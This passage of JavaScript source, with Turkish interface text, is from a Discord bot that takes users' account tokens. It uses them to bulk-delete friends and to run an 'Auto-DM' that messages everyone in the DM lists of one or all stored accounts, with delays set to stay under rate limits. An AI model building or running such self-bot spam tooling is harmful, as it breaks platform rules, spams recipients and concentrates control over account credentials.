          return interaction.update({ content: '⚠️ Hesap bulunamadı. Lütfen **Temizle** butonuna tekrar basın.', components: [] });
        }

        if (choiceVal === 'all_friends') {
          if (allFriends.length === 0) {
            return interaction.update({ content: 'ℹ️ Bu hesapta silinecek arkadaş bulunmuyor.', components: [] });
          }

          await interaction.update({
            content: `🧹 **${account.name} (${account.username})** hesabındaki **${allFriends.length}** arkadaş siliniyor...`,
            components: []
          });

          const jobState = { cancelled: false, accountName: `${account.name} (${account.username})` };
          if (!activeCleaners.has(userId)) activeCleaners.set(userId, []);
          activeCleaners.get(userId).push(jobState);

          try {
            const { removedCount, failCount } = await removeFriendsBulk(account.token, allFriends, jobState);
            const list = activeCleaners.get(userId) || [];
            activeCleaners.set(userId, list.filter((j) => j !== jobState));

            const resultMessage = jobState.cancelled
              ? `🛑 Toplu arkadaş silme işlemi durduruldu.\n👤 **Hesap:** ${account.name} (${account.username})\n🗑️ **Silinen Arkadaş Sayısı:** **${removedCount}**\n❌ **Başarısız:** **${failCount}**`
              : `✅ **Arkadaş Listesi Temizleme Tamamlandı!**\n👤 **Hesap:** ${account.name} (${account.username})\n🗑️ **Silinen Arkadaş Sayısı:** **${removedCount}**\n❌ **Başarısız:** **${failCount}**`;

            try {
              await interaction.user.send(resultMessage);
            } catch {}

            return interaction.editReply({ content: resultMessage });
          } catch (err) {
            const list = activeCleaners.get(userId) || [];
            activeCleaners.set(userId, list.filter((j) => j !== jobState));
            return interaction.editReply({ content: `❌ Hata oluştu: ${err.message}` });
          }
        }

        const selectedFriend = activeList[parseInt(choiceVal, 10)];
        if (!selectedFriend) {
          return interaction.update({ content: '⚠️ Arkadaş seçimi zaman aşımına uğradı. Lütfen **Temizle** butonuna tekrar basın.', components: [] });
        }

        await interaction.update({
          content: `🧹 **${selectedFriend.label}** arkadaş listesinden siliniyor...`,
          components: []
        });

        const result = await removeSingleFriend(account.token, selectedFriend.userId);
        const resultMessage = result.success
          ? `✅ **Arkadaş Silme Tamamlandı!**\n👤 **Hesap:** ${account.name} (${account.username})\n🗑️ **Silinen Kişi:** **${selectedFriend.label}** (\`${selectedFriend.userId}\`)`
          : `❌ **${selectedFriend.label}** silinemedi (HTTP ${result.status}).`;

        if (result.success) {
          try {
            await interaction.user.send(resultMessage);
          } catch {}
        }

        return interaction.editReply({ content: resultMessage });
      }

      if (interaction.isButton() && cid === `${p}_stop_all`) {
        const jobs = activeCleaners.get(userId) || [];
        if (jobs.length === 0) {
          return interaction.reply({ content: 'ℹ️ Şu anda devam eden arkadaş temizleme işlemi bulunmuyor.', ephemeral: true });
        }
        for (const j of jobs) {
          j.cancelled = true;
        }
        activeCleaners.set(userId, []);
        return interaction.reply({ content: `🛑 Devam eden **${jobs.length}** arkadaş temizleme işlemi durduruldu.`, ephemeral: true });
      }
    }

    // --- 9. AUTO-DM BOTU ---
    if (p === 'auto_dm') {
      const activeJobs = state.activeJobs;

      if (interaction.isButton() && cid === `${p}_start_autodm`) {
        const tokens = userTokens.get(userId);
        if (!tokens || tokens.length === 0) {
          return interaction.reply({
            content: '⚠️ Önce "Token Ekle" veya "Toplu Token Ekle" butonundan bir hesap eklemelisiniz!',
            ephemeral: true
          });
        }

        const menu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_select_account`)
          .setPlaceholder('Auto-DM gönderecek hesabı seçin...')
          .addOptions([
            { label: 'Bütün Hesaplar', value: 'all_accounts', description: 'Eklediğiniz bütün hesapların DM listesindekilere gönderir' },
            ...tokens.map((t, idx) => ({
              label: `${t.name} (${t.username})`.slice(0, 100),
              value: idx.toString(),
              description: `Seçilen hesap: ${t.name}`.slice(0, 100),
              emoji: '👤'
            }))
          ]);

        return interaction.reply({
          content: 'DM listesindekilere mesaj göndermek istediğiniz hesabı seçin:',
          components: [new ActionRowBuilder().addComponents(menu)],
          ephemeral: true
        });
      }

      if (interaction.isStringSelectMenu() && cid === `${p}_select_account`) {
        const modal = new ModalBuilder()
          .setCustomId(`${p}_modal_${interaction.values[0]}`)
          .setTitle('Auto-DM Gönderim Ayarları');

        modal.addComponents(
          new ActionRowBuilder().addComponents(
            new TextInputBuilder()
              .setCustomId('dm_message_text')
              .setLabel('DM yerindekilere gönderilecek mesaj')
              .setPlaceholder('Göndermek istediğiniz mesajı yazın...')
              .setStyle(TextInputStyle.Paragraph)
              .setRequired(true)
          ),
          new ActionRowBuilder().addComponents(
            new TextInputBuilder()
              .setCustomId('excluded_user_ids')
              .setLabel('Gönderilmeyecek kişilerin ID-si (Her satıra 1 ID)')
              .setPlaceholder('1184518857679962186\n987654321098765432')
              .setStyle(TextInputStyle.Paragraph)
              .setRequired(false)
          ),
          new ActionRowBuilder().addComponents(
            new TextInputBuilder()
              .setCustomId('delay_seconds')
              .setLabel('Mesaj arası bekleme (saniye, min 2.2)')
              .setPlaceholder('3')
              .setStyle(TextInputStyle.Short)
              .setRequired(false)
          )
        );

        return interaction.showModal(modal);
      }

      if (interaction.isModalSubmit() && cid.startsWith(`${p}_modal_`)) {
        const selectedValue = cid.replace(`${p}_modal_`, '');
        const messageText = interaction.fields.getTextInputValue('dm_message_text').trim();
        const excludedRaw = interaction.fields.getTextInputValue('excluded_user_ids');
        const delayRaw = interaction.fields.getTextInputValue('delay_seconds').trim();

        if (!messageText) {
          return interaction.reply({ content: '❌ Gönderilecek mesaj boş olamaz!', ephemeral: true });
        }

        const parsedDelay = parseFloat(delayRaw);
        const delaySec = !isNaN(parsedDelay) && parsedDelay >= 2.2 ? parsedDelay : 3;
        const excludedSet = parseExcludedIds(excludedRaw);

        const tokens = userTokens.get(userId) || [];
        const targetTokens = selectedValue === 'all_accounts'
          ? tokens
          : [tokens[parseInt(selectedValue, 10)]].filter(Boolean);

        if (targetTokens.length === 0) {
          return interaction.reply({ content: '❌ Seçilen hesap bulunamadı.', ephemeral: true });
        }

        await interaction.reply({
          content: `📨 **Auto-DM Başlatıldı!**\n👤 **Hesap Sayısı:** ${targetTokens.length}\n🚫 **İstisna ID Sayısı:** ${excludedSet.size}\n⏱️ **Bekleme:** ${delaySec} sn. (Discord rate-limit koruması aktif)`,
          ephemeral: true
        });

        const jobState = { cancelled: false };
        if (!activeJobs.has(userId)) activeJobs.set(userId, []);
        activeJobs.get(userId).push(jobState);

        const summaries = [];
        for (const acc of targetTokens) {
          if (jobState.cancelled) break;
          try {
            const sum = await runAutoDmForAccount(acc, messageText, excludedSet, delaySec, jobState);
            summaries.push(
              `• **${sum.accountLabel}**: Gönderildi: **${sum.sentCount}** | Atlandı: **${sum.skippedCount}** | Hata: **${sum.failCount}**`
            );
          } catch (err) {
            summaries.push(`• **${acc.name} (${acc.username})**: ❌ Hata: ${err.message}`);
          }
        }

        const currentList = activeJobs.get(userId) || [];
        activeJobs.set(userId, currentList.filter((j) => j !== jobState));

        const finalText = jobState.cancelled
          ? `🛑 **Auto-DM işlemi durduruldu!**\n${summaries.join('\n')}`
          : `✅ **Auto-DM Tamamlandı!**\n${summaries.join('\n')}`;

        await interaction.followUp({ content: finalText, ephemeral: true }).catch(() => {});
      }

      if (interaction.isButton() && cid === `${p}_stop_all`) {
        const jobs = activeJobs.get(userId) || [];
        if (jobs.length === 0) {
          return interaction.reply({ content: 'ℹ️ Şu anda devam eden Auto-DM işlemi bulunmuyor.', ephemeral: true });
        }
        for (const j of jobs) {
          j.cancelled = true;
        }
        activeJobs.set(userId, []);
        return interaction.reply({ content: `🛑 Devam eden **${jobs.length}** Auto-DM işlemi durduruldu.`, ephemeral: true });
      }
    }
  } catch (err) {
    console.error(`[${title}] Interaction hatası:`, err);
    if (!interaction.replied && !interaction.deferred) {
      await interaction.reply({ content: '❌ İşlem sırasında bir hata oluştu.', ephemeral: true }).catch(() => {});
    }
  }
});

if (!process.env.DISCORD_TOKEN) {
  console.error('❌ HATA: DISCORD_TOKEN environment değişkeni bulunamadı! Render panelinden ekleyin.');
  process.exit(1);
}

client.login(process.env.DISCORD_TOKEN);
